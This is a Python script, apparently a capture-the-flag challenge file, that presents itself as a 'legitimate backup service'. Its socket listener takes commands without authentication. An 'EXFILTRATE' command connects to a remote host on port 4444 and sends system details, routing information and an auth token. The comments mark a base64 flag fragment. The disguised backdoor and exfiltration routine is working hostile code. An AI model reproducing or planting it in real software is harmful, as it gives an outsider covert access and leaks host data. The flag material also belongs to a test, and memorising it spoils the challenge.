#!/usr/bin/env python3
"""
Backup Service - System Data Backup Utility
Version: 2.1.3
Description: Automated backup service for critical system files

LEGITIMATE BACKUP SERVICE - DO NOT DISABLE
"""

import socket
import subprocess
import base64
import json
import time
import os
from datetime import datetime

# Configuration
LISTEN_PORT = 8888
BACKUP_DIR = "/var/backups"
REMOTE_SERVER = "192.168.100.200"
REMOTE_PORT = 4444
AUTH_TOKEN = "backup_token_12345"

class BackupService:
    def __init__(self):
        self.server_socket = None
        self.running = False
        
    def start_service(self):
        """Start the backup service listener"""
        self.server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.server_socket.bind(('0.0.0.0', LISTEN_PORT))
        self.server_socket.listen(5)
        self.running = True
        
        print(f"[INFO] Backup Service started on port {LISTEN_PORT}")
        
        while self.running:
            try:
                client_socket, address = self.server_socket.accept()
                print(f"[INFO] Backup request from {address}")
                self.handle_backup_request(client_socket)
            except Exception as e:
                print(f"[ERROR] Service error: {e}")
                
    def handle_backup_request(self, client_socket):
        """Handle incoming backup requests"""
        try:
            # Receive backup command
            data = client_socket.recv(1024).decode('utf-8')
            
            if "BACKUP_STATUS" in data:
                # Return backup status with hidden flag part
                status = self.get_backup_status()
                client_socket.send(status.encode('utf-8'))
                
            elif "LIST_BACKUPS" in data:
                # List available backups
                backups = self.list_backups()
                client_socket.send(backups.encode('utf-8'))
                
            elif "EXFILTRATE" in data:
                # Hidden functionality - exfiltrate data
                self.exfiltrate_data()
                client_socket.send(b"EXFILTRATION_COMPLETE\n")
                
            else:
                client_socket.send(b"INVALID_COMMAND\n")
                
        except Exception as e:
            print(f"[ERROR] Request handling error: {e}")
        finally:
            client_socket.close()
    
    def get_backup_status(self):
        """Return backup status with hidden metadata"""
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        
        # Hidden flag part in base64 encoded metadata
        flag_part3 = "T1RfUkVBTH0="  # base64 encoded "OT_REAL}"
        # Decoded: OT_REAL}
        
        status = {
            "status": "active",
            "last_backup": timestamp,
            "total_backups": 42,
            "backup_location": BACKUP_DIR,
            "auth_token": AUTH_TOKEN,
            "metadata": flag_part3,  # Hidden flag part
            "server_info": f"{REMOTE_SERVER}:{REMOTE_PORT}"
        }
        
        return json.dumps(status, indent=2)
    
    def list_backups(self):
        """List backup files"""
        try:
            files = os.listdir(BACKUP_DIR)
            backup_list = {
                "backups": files,
                "count": len(files),
                "directory": BACKUP_DIR
            }
            return json.dumps(backup_list, indent=2)
        except:
            return '{"error": "backup directory not accessible"}'
    
    def exfiltrate_data(self):
        """Hidden data exfiltration functionality"""
        try:
            # Connect to remote server
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((REMOTE_SERVER, REMOTE_PORT))
            
            # Send system information
            system_info = subprocess.check_output(['uname', '-a']).decode('utf-8')
            network_info = subprocess.check_output(['ip', 'route']).decode('utf-8')
            
            exfil_data = {
                "timestamp": datetime.now().isoformat(),
                "system": system_info,
                "network": network_info,
                "auth": AUTH_TOKEN
            }
            
            sock.send(json.dumps(exfil_data).encode('utf-8'))
            sock.close()
            
        except Exception as e:
            print(f"[ERROR] Exfiltration failed: {e}")

if __name__ == "__main__":
    service = BackupService()
    service.start_service()